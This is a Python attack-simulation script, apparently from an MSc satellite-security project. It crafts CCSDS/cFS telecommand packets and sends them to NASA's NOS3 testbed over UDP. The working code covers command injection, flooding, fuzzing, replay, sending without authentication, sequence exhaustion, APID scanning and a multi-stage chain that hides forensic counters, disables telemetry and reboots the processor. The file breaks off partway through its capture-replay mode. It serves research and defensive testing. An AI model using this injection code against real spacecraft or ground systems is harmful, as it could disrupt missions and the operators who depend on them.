#!/usr/bin/env python3
"""
Telecommand Injection Attack Simulation for NOS3
=================================================

Simulates unauthorised command injection against a small-satellite flight
software stack running inside NASA's NOS3 environment.  Commands are
constructed using the CCSDS Space Packet Protocol (CCSDS 133.0-B-2) and
the CCSDS Telecommand Transfer Frame (CCSDS 232.0-B-4) format expected by
the cFS (core Flight System) command-ingest application.

Attack modes
------------
1.  single             – inject one crafted CCSDS command (e.g. no-op, reboot, mode-change)
2.  flood              – rapid-fire CCSDS command stream to overwhelm the command pipeline
3.  fuzz               – send malformed / boundary-value CCSDS packets to probe parser robustness
4.  replay             – capture a legitimate CCSDS command and re-send it after a delay
5.  auth_bypass        – send valid-looking CCSDS commands without the expected HMAC field
6.  seq_exhaust        – rapidly increment CCSDS sequence counter to cause rollover / DoS
7.  apid_scan          – sweep APID space (0x000–0x7FF) to identify live applications
8.  multi_stage        – orchestrated escalation chain: recon → inject → escalate → reboot
9.  mitm               – man-in-the-middle: sniff command port, log, optionally corrupt & forward
10. rate_limit_probe   – ramp up send rate empirically until pipeline drops are detected
11. capture_replay     – load a ccsds-sniffer.py JSONL capture file and replay real packets

CCSDS Packet Structure (CCSDS 133.0-B-2)
-----------------------------------------
Primary Header (6 bytes):
  [15:13] Version = 000
  [12]    Packet Type: 1 = telecommand
  [11]    Sec Header Flag: 1 = present
  [10:0]  APID (11 bits)
  [31:30] Seq Flags: 11 = standalone
  [29:16] Sequence Count (14 bits)
  [47:32] Data Length = (bytes after primary header) - 1

Secondary Header (cFS, 2 bytes):
  [7:0]   Function Code (7 bits, MSB = 0)
  [15:8]  XOR Checksum

Telecommand Transfer Frame (CCSDS 232.0-B-4):
  Primary Header (5 bytes) + Data Field + Frame Error Control (2 bytes CRC-16)

All modes support --dry-run for safe demonstration without a live NOS3 instance.

Usage
-----
    python3 telecommand-injection.py --mode single --target-cmd noop --dry-run
    python3 telecommand-injection.py --mode flood --count 500 --delay 0.01
    python3 telecommand-injection.py --mode fuzz --count 100 --dry-run
    python3 telecommand-injection.py --mode seq_exhaust --target-cmd noop --seq-log-stride 512
    python3 telecommand-injection.py --mode apid_scan --dry-run
    python3 telecommand-injection.py --mode multi_stage --dry-run
    python3 telecommand-injection.py --config ../configs/nos3-config.yaml
    python3 telecommand-injection.py --output-format csv --mode flood --dry-run

Author : Shrivatsa Deshpande
Project: MSc Cyber Security – Cybersecurity Assessment of Small Satellites
"""

from __future__ import annotations

import argparse
import csv
import hashlib
import hmac as hmac_lib
import json
import logging
import os
import queue
import random
import socket
import struct
import sys
import threading
import time
try:
    import yaml
except ImportError:
    yaml = None  # Optional: only needed when --config is used
from dataclasses import asdict, dataclass, field
from datetime import datetime, timezone
from enum import Enum
from pathlib import Path
from typing import Optional

# Require Python 3.9+ for str.removesuffix
if sys.version_info < (3, 9):
    raise RuntimeError("Python 3.9 or later is required.")

# ---------------------------------------------------------------------------
# Constants – CCSDS & cFS defaults
# ---------------------------------------------------------------------------

# CCSDS Space Packet Protocol (CCSDS 133.0-B-2) primary-header fields
CCSDS_VERSION         = 0   # 3 bits – always 000 for version 1
CCSDS_TYPE_CMD        = 1   # 1 bit  – 1 = telecommand
CCSDS_SEC_HDR_FLAG    = 1   # 1 bit  – secondary header present
CCSDS_SEQ_STANDALONE  = 3   # 2 bits – 11 = standalone packet (not segmented)

# CCSDS Telecommand Transfer Frame (CCSDS 232.0-B-4) defaults
TC_FRAME_VERSION      = 0   # 2 bits
TC_BYPASS_FLAG        = 0   # 1 bit – 0 = sequence-checked frame
TC_CTRL_CMD_FLAG      = 0   # 1 bit – 0 = data transfer
TC_SPACECRAFT_ID      = 0   # 10 bits – mission-specific
TC_VIRTUAL_CHANNEL_ID = 0   # 6 bits
TC_FRAME_LEN_MAX      = 1024

# Default cFS Application Process IDs (configurable via YAML)
DEFAULT_CMD_APIDS = {
    "noop":             0x1880,  # CI_LAB / Command Ingest no-op
    "reset_ctrs":       0x1881,  # CI_LAB reset counters
    "reboot":           0x1806,  # Executive Services processor reset
    "mode_change":      0x1882,  # Hypothetical mode-change command
    "tlm_enable":       0x1890,  # Telemetry Output enable
    "tlm_disable":      0x1891,  # Telemetry Output disable
    "enable_output":    0x1880,  # Alias for CI TO_ENABLE_OUTPUT
    "safe_mode":        0x1883,  # Enter safe operational mode
}

# Default command function codes
DEFAULT_CMD_FNCODES = {
    "noop":        0,
    "reset_ctrs":  1,
    "reboot":      2,
    "mode_change": 3,
    "tlm_enable":  4,
    "tlm_disable": 5,
    "enable_output": 6,
    "safe_mode":   7,
}

# Default NOS3 network settings
DEFAULT_CMD_HOST = "127.0.0.1"
DEFAULT_CMD_PORT = 5010   # cFS CI_LAB UDP command ingest
DEFAULT_TLM_PORT = 5011   # COSMOS telemetry interface

# Logging format
LOG_FMT  = "%(asctime)s | %(levelname)-8s | %(message)s"
LOG_DATE = "%Y-%m-%dT%H:%M:%S"


# ---------------------------------------------------------------------------
# CRC-16 CCITT (for TC Transfer Frame Error Control Field)
# ---------------------------------------------------------------------------

def crc16_ccitt(data: bytes, crc: int = 0xFFFF) -> int:
    """Compute CRC-16/CCITT (poly 0x1021) over data bytes.
    Used as the TC Transfer Frame Error Control Field per CCSDS 232.0-B-4.
    The CRC is computed over all frame bytes EXCEPT the 2-byte FEC field itself.
    """
    for byte in data:
        crc ^= byte << 8
        for _ in range(8):
            if crc & 0x8000:
                crc = (crc << 1) ^ 0x1021
            else:
                crc <<= 1
            crc &= 0xFFFF
    return crc


# ---------------------------------------------------------------------------
# Progress bar helper (no external dependencies)
# ---------------------------------------------------------------------------

def _progress(current: int, total: int, width: int = 40) -> None:
    """Write a simple carriage-return progress bar to stderr."""
    pct = current / max(total, 1)
    filled = int(width * pct)
    bar = "█" * filled + "░" * (width - filled)
    sys.stderr.write(f"\r  [{bar}] {current}/{total} ({100*pct:.0f}%)")
    sys.stderr.flush()
    if current >= total:
        sys.stderr.write("\n")
        sys.stderr.flush()


# ---------------------------------------------------------------------------
# Data classes
# ---------------------------------------------------------------------------

class AttackMode(str, Enum):
    SINGLE          = "single"
    FLOOD           = "flood"
    FUZZ            = "fuzz"
    REPLAY          = "replay"
    AUTH_BYPASS     = "auth_bypass"
    SEQ_EXHAUST     = "seq_exhaust"
    APID_SCAN       = "apid_scan"
    MULTI_STAGE     = "multi_stage"
    MITM            = "mitm"
    RATE_LIMIT_PROBE = "rate_limit_probe"
    CAPTURE_REPLAY  = "capture_replay"


@dataclass
class CCSDSCommandPacket:
    """Represents a CCSDS Space Packet (133.0-B-2) with a cFS secondary header."""

    apid: int                        # Application Process Identifier (11 bits)
    function_code: int = 0           # cFS command function code (7 bits)
    sequence_count: int = 0          # Packet sequence count (14 bits)
    payload: bytes = b""             # Optional payload bytes
    checksum: Optional[int] = None   # Override computed cFS XOR checksum
    use_transfer_frame: bool = False  # Wrap in TC Transfer Frame

    # ---- primary header ----

    def primary_header(self) -> bytes:
        """Build the 6-byte CCSDS primary header per CCSDS 133.0-B-2."""
        # Word 0: version(3) | type(1) | sec-hdr-flag(1) | APID(11)
        word0 = (
            (CCSDS_VERSION << 13)
            | (CCSDS_TYPE_CMD << 12)
            | (CCSDS_SEC_HDR_FLAG << 11)
            | (self.apid & 0x07FF)
        )
        # Word 1: seq-flags(2) | seq-count(14)
        word1 = (CCSDS_SEQ_STANDALONE << 14) | (self.sequence_count & 0x3FFF)
        # Word 2: data length = (bytes after primary header) − 1
        data_length = self._secondary_header_len() + len(self.payload) - 1
        return struct.pack(">HHH", word0, word1, data_length)

    # ---- secondary header ----

    def secondary_header(self) -> bytes:
        """Build the 2-byte cFS command secondary header: fc + XOR checksum."""
        cs = self.checksum if self.checksum is not None else self._compute_checksum()
        return struct.pack(">BB", self.function_code & 0x7F, cs & 0xFF)

    # ---- serialisation ----

    def to_bytes(self) -> bytes:
        """Serialise the CCSDS Space Packet."""
        return self.primary_header() + self.secondary_header() + self.payload

    def to_transfer_frame(self) -> bytes:
        """
        Wrap the Space Packet in a CCSDS TC Transfer Frame (CCSDS 232.0-B-4).

        TC Frame Primary Header (5 bytes):
          [15:14] Frame Version Number = 00
          [13]    Bypass Flag
          [12]    Control/Command Flag
          [11:10] Reserved = 00
          [9:0]   Spacecraft ID (10 bits)
          [21:16] Virtual Channel ID (6 bits)
          [15:10] Reserved = 000000
          [9:0]   Frame Length − 1 (10 bits)
          [7:0]   Frame Sequence Number (8 bits)

        Data Field: Space Packet payload
        Frame Error Control: CRC-16/CCITT (2 bytes) — computed over all
        preceding frame bytes (header + data field), per CCSDS 232.0-B-4 §4.1.4.2.
        """
        sp = self.to_bytes()
        # Total frame = 5 (hdr) + len(sp) + 2 (FEC)
        frame_len = 5 + len(sp) + 2

        hdr_word0 = (
            (TC_FRAME_VERSION << 14)
            | (TC_BYPASS_FLAG << 13)
            | (TC_CTRL_CMD_FLAG << 12)
            | (TC_SPACECRAFT_ID & 0x03FF)
        )
        vcid_word = (TC_VIRTUAL_CHANNEL_ID & 0x3F) << 10
        frame_len_field = (frame_len - 1) & 0x03FF
        hdr_word1 = vcid_word | frame_len_field

        seq_num = self.sequence_count & 0xFF

        frame_hdr = struct.pack(">HHB", hdr_word0, hdr_word1, seq_num)
        frame_body = frame_hdr + sp
        # CRC-16/CCITT over all frame bytes before the 2-byte FEC field
        fec = crc16_ccitt(frame_body)
        return frame_body + struct.pack(">H", fec)

    def hex_dump(self) -> str:
        """Human-readable hex dump of the Space Packet."""
        raw = self.to_bytes()
        return " ".join(f"{b:02X}" for b in raw)

    def frame_hex_dump(self) -> str:
        """Human-readable hex dump of the TC Transfer Frame."""
        raw = self.to_transfer_frame()
        return " ".join(f"{b:02X}" for b in raw)

    # ---- internals ----

    @staticmethod
    def _secondary_header_len() -> int:
        return 2  # function_code byte + checksum byte

    def _compute_checksum(self) -> int:
        """XOR-based checksum over the full packet (cFS convention)."""
        blob = self.primary_header() + struct.pack(">B", self.function_code) + self.payload
        cs = 0xFF
        for b in blob:
            cs ^= b
        return cs


@dataclass
class AttackResult:
    """Structured record of a single attack action."""

    timestamp: str
    mode: str
    target_command: str
    apid: int
    function_code: int
    packet_hex: str
    packet_size: int
    frame_hex: str
    frame_size: int
    crc16: int
    transmitted: bool
    response_received: bool = False
    response_bytes: int = 0
    response_time_ms: float = 0.0
    stride_category: str = ""
    mitigated: bool = False          # True when running in mitigation-aware mode
    detected_by_mitigation: bool = False  # True when mitigation would have blocked this
    notes: str = ""

    def to_dict(self) -> dict:
        return asdict(self)


# ---------------------------------------------------------------------------
# Attack Logger
# ---------------------------------------------------------------------------

class AttackLogger:
    """Writes structured JSON-lines or CSV log files for post-run evaluation."""

    def __init__(self, log_dir: Path, run_id: str, fmt: str = "jsonl"):
        self.log_dir = log_dir
        self.log_dir.mkdir(parents=True, exist_ok=True)
        self.run_id = run_id
        self.fmt = fmt
        self.results: list[AttackResult] = []

        ext = "jsonl" if fmt == "jsonl" else "csv"
        self.log_path = self.log_dir / f"tc_inject_{run_id}.{ext}"
        self._fh = open(self.log_path, "w", encoding="utf-8", newline="")

        if fmt == "csv":
            self._csv = csv.writer(self._fh)
            self._csv.writerow([
                "timestamp", "mode", "target_command", "apid", "function_code",
                "packet_size", "frame_size", "crc16", "transmitted",
                "response_received", "response_time_ms", "stride_category",
                "mitigated", "detected_by_mitigation", "notes",
            ])
        else:
            self._csv = None

    def record(self, result: AttackResult) -> None:
        self.results.append(result)
        if self.fmt == "jsonl":
            self._fh.write(json.dumps(result.to_dict()) + "\n")
        else:
            self._csv.writerow([
                result.timestamp, result.mode, result.target_command,
                f"0x{result.apid:04X}", result.function_code,
                result.packet_size, result.frame_size, f"0x{result.crc16:04X}",
                result.transmitted, result.response_received,
                result.response_time_ms, result.stride_category,
                result.mitigated, result.detected_by_mitigation, result.notes,
            ])
        self._fh.flush()

    def summary(self) -> dict:
        total = len(self.results)
        transmitted = sum(1 for r in self.results if r.transmitted)
        responses = sum(1 for r in self.results if r.response_received)
        detected = sum(1 for r in self.results if r.detected_by_mitigation)
        avg_resp = 0.0
        if responses:
            avg_resp = sum(r.response_time_ms for r in self.results if r.response_received) / responses
        by_stride: dict[str, int] = {}
        for r in self.results:
            if r.stride_category:
                by_stride[r.stride_category] = by_stride.get(r.stride_category, 0) + 1
        return {
            "run_id": self.run_id,
            "total_packets": total,
            "transmitted": transmitted,
            "responses_received": responses,
            "success_rate_pct": round(100 * responses / max(transmitted, 1), 2),
            "avg_response_ms": round(avg_resp, 3),
            "detected_by_mitigation": detected,
            "mitigation_block_rate_pct": round(100 * detected / max(total, 1), 2),
            "by_stride_category": by_stride,
        }

    def close(self) -> None:
        summary = self.summary()
        if self.fmt == "jsonl":
            self._fh.write(json.dumps({"_summary": summary}) + "\n")
        self._fh.close()
        logging.info("Attack log written to %s", self.log_path)
        logging.info("Summary: %s", json.dumps(summary, indent=2))

        # Pretty console summary
        print("\n" + "=" * 60)
        print("TELECOMMAND INJECTION SUMMARY")
        print("=" * 60)
        for k, v in summary.items():
            if k != "by_stride_category":
                print(f"  {k:<35} {v}")
        if summary["by_stride_category"]:
            print("  STRIDE breakdown:")
            for cat, cnt in summary["by_stride_category"].items():
                print(f"    {cat:<33} {cnt}")
        print("=" * 60 + "\n")


# ---------------------------------------------------------------------------
# Telecommand Injector
# ---------------------------------------------------------------------------

class TelecommandInjector:
    """Builds CCSDS-formatted packets and optionally transmits them to NOS3."""

    def __init__(
        self,
        host: str = DEFAULT_CMD_HOST,
        port: int = DEFAULT_CMD_PORT,
        apids: Optional[dict] = None,
        fncodes: Optional[dict] = None,
        dry_run: bool = True,
        log_dir: Path = Path("../logs"),
        hmac_key: Optional[bytes] = None,
        use_transfer_frame: bool = False,
        sdls_mode: bool = False,
        output_format: str = "jsonl",
        mitigations: Optional[dict] = None,
    ):
        self.host = host
        self.port = port
        self.apids = apids or dict(DEFAULT_CMD_APIDS)
        self.fncodes = fncodes or dict(DEFAULT_CMD_FNCODES)
        self.dry_run = dry_run
        self.hmac_key = hmac_key
        self.use_transfer_frame = use_transfer_frame
        self.sdls_mode = sdls_mode   # Simulate Space Data Link Security (SDLS)
        self.seq_counter = 0
        self.mitigations = mitigations or {}

        # Mitigation-aware mode: read auth settings from config
        cmd_auth = self.mitigations.get("command_authentication", {})
        self.mitigation_enabled = cmd_auth.get("enabled", False)
        self.mitigation_max_seq_gap = cmd_auth.get("max_sequence_gap", 5)
        self._last_accepted_seq: Optional[int] = None

        run_id = datetime.now(timezone.utc).strftime("%Y%m%d_%H%M%S")
        self.logger = AttackLogger(log_dir, run_id, fmt=output_format)

        self._sock: Optional[socket.socket] = None
        if not self.dry_run:
            self._sock = socket.socket(socket.AF_INET, socket.SOCK_DGRAM)
            self._sock.settimeout(2.0)

    # ---- sequence counter ----

    def _next_seq(self) -> int:
        seq = self.seq_counter
        self.seq_counter = (self.seq_counter + 1) & 0x3FFF  # 14-bit wraparound
        return seq

    # ---- mitigation checks ----

    def _mitigation_would_block(self, pkt: CCSDSCommandPacket, has_hmac: bool) -> bool:
        """Return True if the active mitigation policy would block this packet."""
        if not self.mitigation_enabled:
            return False
        # Check 1: HMAC authentication
        if not has_hmac:
            return True
        # Check 2: Sequence gap check
        if self._last_accepted_seq is not None:
            gap = (pkt.sequence_count - self._last_accepted_seq) & 0x3FFF
            if gap > self.mitigation_max_seq_gap:
                return True
        return False

    # ---- packet construction ----

    def build_packet(
        self,
        cmd_name: str,
        payload: bytes = b"",
        corrupt_checksum: bool = False,
        skip_hmac: bool = False,
        force_apid: Optional[int] = None,
        force_fc: Optional[int] = None,
        force_seq: Optional[int] = None,
    ) -> CCSDSCommandPacket:
        """Construct a CCSDS Space Packet for the given command name."""
        apid = force_apid if force_apid is not None else self.apids.get(cmd_name, 0x1880)
        fc   = force_fc   if force_fc   is not None else self.fncodes.get(cmd_name, 0)
        seq  = force_seq  if force_seq  is not None else self._next_seq()

        # HMAC authentication tag — appended to payload when a key is configured.
        # Uses the canonical hmac.new(key, msg, digestmod) call per stdlib docs.
        if self.hmac_key and not skip_hmac:
            tag = hmac_lib.new(self.hmac_key, payload, hashlib.sha256).digest()[:8]
            payload = payload + tag

        # SDLS simulation: prepend a 4-byte security header (version + SPI)
        if self.sdls_mode:
            spi = random.randint(1, 15)           # Security Parameter Index
            payload = struct.pack(">HH", 0x0001, spi) + payload

        pkt = CCSDSCommandPacket(
            apid=apid,
            function_code=fc,
            sequence_count=seq,
            payload=payload,
            use_transfer_frame=self.use_transfer_frame,
        )

        if corrupt_checksum:
            # Override the computed XOR checksum with a random invalid value
            pkt.checksum = random.randint(0, 255)

        return pkt

    # ---- transmission ----

    def _send(self, pkt: CCSDSCommandPacket, stride: str = "",
              has_hmac: bool = False) -> AttackResult:
        """Transmit the CCSDS packet (or frame) and record the result."""
        raw_sp = pkt.to_bytes()
        raw_frame = pkt.to_transfer_frame()
        # CRC-16/CCITT computed over all frame bytes preceding the 2-byte FEC field
        crc = crc16_ccitt(raw_frame[:-2])
        wire_bytes = raw_frame if self.use_transfer_frame else raw_sp

        blocked = self._mitigation_would_block(pkt, has_hmac)

        result = AttackResult(
            timestamp=datetime.now(timezone.utc).isoformat() + "Z",
            mode="transmit",
            target_command="",
            apid=pkt.apid,
            function_code=pkt.function_code,
            packet_hex=pkt.hex_dump(),
            packet_size=len(raw_sp),
            frame_hex=pkt.frame_hex_dump(),
            frame_size=len(raw_frame),
            crc16=crc,
            transmitted=False,
            stride_category=stride,
            mitigated=self.mitigation_enabled,
            detected_by_mitigation=blocked,
        )

        if self.dry_run:
            result.notes = "dry-run; packet not transmitted"
            logging.debug(
                "[DRY-RUN] SP (%d B): %s | TF (%d B) CRC=0x%04X | blocked=%s",
                len(raw_sp), pkt.hex_dump(), len(raw_frame), crc, blocked,
            )
        elif blocked:
            result.notes = "blocked by mitigation policy"
            logging.info(
                "[BLOCKED] APID=0x%04X FC=%d SEQ=%d — mitigation policy rejected packet",
                pkt.apid, pkt.function_code, pkt.sequence_count,
            )
        else:
            try:
                t0 = time.monotonic()
                self._sock.sendto(wire_bytes, (self.host, self.port))
                result.transmitted = True
                if self._last_accepted_seq is not None or self.mitigation_enabled:
                    self._last_accepted_seq = pkt.sequence_count
                logging.info(
                    "[SENT] %d bytes → %s:%d | APID=0x%04X FC=%d SEQ=%d",
                    len(wire_bytes), self.host, self.port,
                    pkt.apid, pkt.function_code, pkt.sequence_count,
                )
                try:
                    resp, _ = self._sock.recvfrom(4096)
                    dt = (time.monotonic() - t0) * 1000
                    result.response_received = True
                    result.response_bytes = len(resp)
                    result.response_time_ms = round(dt, 3)
                    logging.info("[RESP] %d bytes in %.1f ms", len(resp), dt)
                except socket.timeout:
                    result.notes = "no response within timeout"
            except OSError as exc:
                result.notes = f"send error: {exc}"
                logging.warning("Send failed: %s", exc)

        return result

    # ---- attack scenarios ----

    def single_inject(self, cmd_name: str = "noop") -> None:
        """Inject a single CCSDS command packet."""
        logging.info("=== Single CCSDS Command Injection: %s ===", cmd_name)
        has_hmac = bool(self.hmac_key)
        pkt = self.build_packet(cmd_name)
        result = self._send(pkt, stride="Spoofing", has_hmac=has_hmac)
        result.mode = AttackMode.SINGLE.value
        result.target_command = cmd_name
        self.logger.record(result)

    def flood_attack(self, cmd_name: str = "noop", count: int = 100, delay: float = 0.01) -> None:
        """Rapid-fire CCSDS command flood — Denial of Service."""
        logging.info("=== CCSDS Flood Attack: %s × %d (delay=%.4fs) ===", cmd_name, count, delay)
        for i in range(count):
            pkt = self.build_packet(cmd_name)
            result = self._send(pkt, stride="Denial of Service")
            result.mode = AttackMode.FLOOD.value
            result.target_command = cmd_name
            result.notes = f"flood packet {i+1}/{count}"
            self.logger.record(result)
            _progress(i + 1, count)
            time.sleep(delay)

    def fuzz_attack(self, iterations: int = 50) -> None:
        """
        Structured CCSDS fuzz attack.
        Tests boundary values in APID, function code, version field, packet type,
        and sequence count, as well as random payload sizes.
        """
        logging.info("=== CCSDS Structured Fuzz Attack: %d iterations ===", iterations)

        # CCSDS-specific boundary values for structured fuzzing
        apid_cases    = [0x0000, 0x0001, 0x07FF, 0x07FE, random.randint(0, 0x7FF)]
        fc_cases      = [0x00, 0x01, 0x7F, 0x80, 0xFF]   # 0x80 sets MSB (illegal in cFS)
        seq_cases     = [0x0000, 0x0001, 0x3FFE, 0x3FFF]  # boundary of 14-bit counter
        version_cases = [0, 1, 7]                          # non-zero version is illegal

        for i in range(iterations):
            strategy = random.choice(["apid_boundary", "fc_boundary", "seq_boundary",
                                      "corrupt_version", "random_payload", "oversized"])

            if strategy == "apid_boundary":
                apid = random.choice(apid_cases)
                fc = random.randint(0, 127)
                payload = os.urandom(random.randint(0, 8))
                note = f"fuzz apid boundary 0x{apid:04X}"
            elif strategy == "fc_boundary":
                apid = random.choice(list(self.apids.values()))
                fc = random.choice(fc_cases)
                payload = os.urandom(random.randint(0, 8))
                note = f"fuzz fc boundary 0x{fc:02X}"
            elif strategy == "seq_boundary":
                apid = random.choice(list(self.apids.values()))
                fc = random.randint(0, 127)
                seq = random.choice(seq_cases)
                payload = os.urandom(random.randint(0, 8))
                note = f"fuzz seq boundary {seq}"
                # corrupt_checksum=True overrides computed checksum with a random invalid value
                pkt = CCSDSCommandPacket(apid=apid, function_code=fc,
                                         sequence_count=seq, payload=payload,
                                         checksum=random.randint(0, 255))
                result = self._send(pkt, stride="Tampering")
                result.mode = AttackMode.FUZZ.value
                result.target_command = f"fuzz_seq_{seq}"
                result.notes = f"fuzz iteration {i+1}/{iterations}; {note}"
                self.logger.record(result)
                time.sleep(0.005)
                continue
            elif strategy == "corrupt_version":
                # Inject a non-zero CCSDS version field (normally always 000)
                apid = random.randint(0, 0x07FF)
                fc = random.randint(0, 127)
                payload_len = random.randint(0, 16)
                payload = os.urandom(payload_len)
                # Build raw bytes with corrupted version field
                bad_version = random.choice([1, 2, 3, 7])
                word0 = (bad_version << 13) | (CCSDS_TYPE_CMD << 12) | (CCSDS_SEC_HDR_FLAG << 11) | (apid & 0x07FF)
                word1 = (CCSDS_SEQ_STANDALONE << 14) | (self._next_seq() & 0x3FFF)
                data_len = 2 + len(payload) - 1
                pkt_raw = struct.pack(">HHH", word0, word1, data_len) + struct.pack(">BB", fc, 0xFF) + payload
                # Send raw bytes directly, bypassing the CCSDSCommandPacket abstraction
                r = AttackResult(
                    timestamp=datetime.now(timezone.utc).isoformat() + "Z",
                    mode=AttackMode.FUZZ.value,
                    target_command=f"fuzz_bad_version_{bad_version}",
                    apid=apid, function_code=fc,
                    packet_hex=" ".join(f"{b:02X}" for b in pkt_raw),
                    packet_size=len(pkt_raw),
                    frame_hex="n/a", frame_size=0, crc16=0,
                    transmitted=not self.dry_run,
                    stride_category="Tampering",
                    notes=f"fuzz iteration {i+1}/{iterations}; corrupt version={bad_version}",
                )
                if not self.dry_run:
                    try:
                        self._sock.sendto(pkt_raw, (self.host, self.port))
                        r.transmitted = True
                    except OSError as exc:
                        r.notes += f"; send error: {exc}"
                else:
                    logging.debug("[DRY-RUN] FUZZ corrupt_version=%d SP: %s",
                                 bad_version, " ".join(f"{b:02X}" for b in pkt_raw))
                self.logger.record(r)
                time.sleep(0.005)
                continue
            elif strategy == "oversized":
                apid = random.randint(0, 0x07FF)
                fc = random.randint(0, 127)
                payload = os.urandom(random.randint(128, 512))  # oversized payload
                note = f"fuzz oversized payload {len(payload)}B"
            else:  # random_payload
                apid = random.randint(0, 0x07FF)
                fc = random.randint(0, 127)
                payload = os.urandom(random.randint(0, 64))
                note = f"fuzz random payload {len(payload)}B"

            # Randomly corrupt the checksum to test parser robustness
            corrupt_checksum = random.random() < 0.5
            pkt = CCSDSCommandPacket(
                apid=apid,
                function_code=fc,
                sequence_count=self._next_seq(),
                payload=payload,
                checksum=random.randint(0, 255) if corrupt_checksum else None,
            )
            result = self._send(pkt, stride="Tampering")
            result.mode = AttackMode.FUZZ.value
            result.target_command = f"fuzz_apid_{apid:#06x}_fc_{fc}"
            result.notes = f"fuzz iteration {i+1}/{iterations}; {note}; corrupt_checksum={corrupt_checksum}"
            self.logger.record(result)
            time.sleep(0.005)

    def replay_attack(self, cmd_name: str = "noop", replay_count: int = 5,
                      replay_delay: float = 2.0) -> None:
        """
        Build one legitimate CCSDS command with a fixed sequence count, then
        replay it multiple times.  Exploits lack of CCSDS sequence-count
        validation in the target command-ingest application.
        """
        logging.info("=== CCSDS Replay Attack: %s × %d (delay=%.1fs) ===",
                     cmd_name, replay_count, replay_delay)
        pkt = self.build_packet(cmd_name)  # capture once – fixed sequence count
        captured_seq = pkt.sequence_count
        for i in range(replay_count):
            result = self._send(pkt, stride="Repudiation")
            result.mode = AttackMode.REPLAY.value
            result.target_command = cmd_name
            result.notes = (
                f"replay {i+1}/{replay_count}; "
                f"replayed CCSDS seq_count={captured_seq} (stale)"
            )
            self.logger.record(result)
            time.sleep(replay_delay)

    def auth_bypass_attack(self, cmd_name: str = "reboot") -> None:
        """
        Send a high-impact CCSDS command without the expected HMAC
        authentication tag.  Demonstrates that the CI_LAB command-ingest
        application performs no HMAC verification by default.
        """
        logging.info("=== CCSDS Auth Bypass Attack: %s (no HMAC) ===", cmd_name)
        # skip_hmac=True intentionally omits the HMAC tag to demonstrate auth bypass
        pkt = self.build_packet(cmd_name, skip_hmac=True)
        result = self._send(pkt, stride="Elevation of Privilege", has_hmac=False)
        result.mode = AttackMode.AUTH_BYPASS.value
        result.target_command = cmd_name
        result.notes = "HMAC authentication tag intentionally omitted; accepted by unauthenticated CI_LAB"
        self.logger.record(result)

    def seq_exhaust_attack(self, cmd_name: str = "noop", rate: float = 0.001,
                           log_stride: int = 512) -> None:
        """
        Rapidly cycle through all 16,384 CCSDS sequence count values for the
        target APID.  When the counter rolls over, the ground station's
        sequence-gap detection may raise false alerts or accept a replayed
        command whose sequence count now appears 'fresh'.  This is a CCSDS
        sequence-counter exhaustion / Denial of Service attack.

        Only every log_stride-th packet is recorded to the log file; a summary
        event is always written at completion.
        """
        logging.info("=== CCSDS Sequence Exhaustion Attack: %s (log_stride=%d) ===",
                     cmd_name, log_stride)
        apid = self.apids.get(cmd_name, 0x1880)
        total = 0x4000  # 16384 possible 14-bit sequence counts
        logged_count = 0

        for seq in range(total):
            pkt = self.build_packet(cmd_name, force_seq=seq)
            result = self._send(pkt, stride="Denial of Service")
            result.mode = AttackMode.SEQ_EXHAUST.value
            result.target_command = cmd_name
            result.notes = (
                f"CCSDS seq_exhaust: APID=0x{apid:04X} "
                f"seq_count={seq}/{total-1} ({100*seq//total}%)"
            )
            # Log only every log_stride-th packet to avoid overwhelming the log file
            if seq % log_stride == 0:
                self.logger.record(result)
                logged_count += 1
                logging.info("Seq exhaustion progress: %d/%d", seq, total)
            _progress(seq + 1, total)
            time.sleep(rate)

        # Always write a final summary event
        summary_result = AttackResult(
            timestamp=datetime.now(timezone.utc).isoformat() + "Z",
            mode=AttackMode.SEQ_EXHAUST.value,
            target_command=cmd_name,
            apid=apid, function_code=self.fncodes.get(cmd_name, 0),
            packet_hex="", packet_size=0, frame_hex="", frame_size=0, crc16=0,
            transmitted=not self.dry_run,
            stride_category="Denial of Service",
            notes=f"seq_exhaust complete: {total} packets sent, {logged_count} logged (stride={log_stride})",
        )
        self.logger.record(summary_result)

    def apid_scan(self, start: int = 0x1800, end: int = 0x19FF,
                  delay: float = 0.05) -> list[int]:
        """
        Sweep the specified APID range, sending a no-op command to each APID.
        APIDs that generate a telemetry response are likely live cFS applications.
        Returns a list of responsive APIDs.
        """
        logging.info("=== CCSDS APID Scan: 0x%04X – 0x%04X ===", start, end)
        responsive: list[int] = []
        total = end - start + 1

        for i, apid in enumerate(range(start, end + 1)):
            pkt = self.build_packet("noop", force_apid=apid, force_fc=0)
            result = self._send(pkt, stride="Information Disclosure")
            result.mode = AttackMode.APID_SCAN.value
            result.target_command = f"apid_probe_0x{apid:04X}"
            result.notes = f"APID scan probe: 0x{apid:04X}"
            self.logger.record(result)
            _progress(i + 1, total)

            if result.response_received:
                logging.info("[LIVE APID] 0x%04X responded (%d bytes, %.1f ms)",
                             apid, result.response_bytes, result.response_time_ms)
                responsive.append(apid)
            time.sleep(delay)

        logging.info("APID scan complete: %d live APIDs found out of %d probed",
                     len(responsive), total)
        return responsive

    def multi_command_inject(self) -> None:
        """
        Multi-stage command injection chain modelling a realistic adversary:
        reconnaissance (no-op probe) → initial access (mode change) → impact (reboot).
        Each stage uses a properly structured CCSDS command packet.
        """
        logging.info("=== Multi-Stage CCSDS Command Injection Chain ===")
        chain = [
            ("noop",        "Reconnaissance: CCSDS no-op probe to confirm command acceptance",    "Information Disclosure"),
            ("reset_ctrs",  "Initial Access: reset counters to clear forensic evidence",           "Tampering"),
            ("tlm_disable", "Execution: disable telemetry output to ground station",               "Denial of Service"),
            ("mode_change", "Execution: alter spacecraft operational mode",                        "Elevation of Privilege"),
            ("reboot",      "Impact: inject processor-reset command to disrupt mission",           "Denial of Service"),
        ]
        for cmd, desc, stride in chain:
            logging.info("  Chain Stage: %s – %s", cmd, desc)
            has_hmac = bool(self.hmac_key)
            pkt = self.build_packet(cmd)
            result = self._send(pkt, stride=stride, has_hmac=has_hmac)
            result.mode = AttackMode.MULTI_STAGE.value
            result.target_command = cmd
            result.notes = f"multi-stage chain: {desc}"
            self.logger.record(result)
            time.sleep(0.5)

    # ---- NEW MODES ----

    def capture_replay_attack(
        self,
        capture_file: Path,
        replay_count: int = 1,
        replay_delay: float = 0.5,
        modify_apid: Optional[int] = None,
        modify_fc:   Optional[int] = None,
    ) -> None:
        """
        Load real CCSDS packets from a ``ccsds-sniffer.py`` JSONL capture file
        and replay them against the target.  This implements a true
        live-capture → replay pipeline: packets are reconstructed byte-for-byte
        from the captured ``raw_hex`` field and re-injected with the original
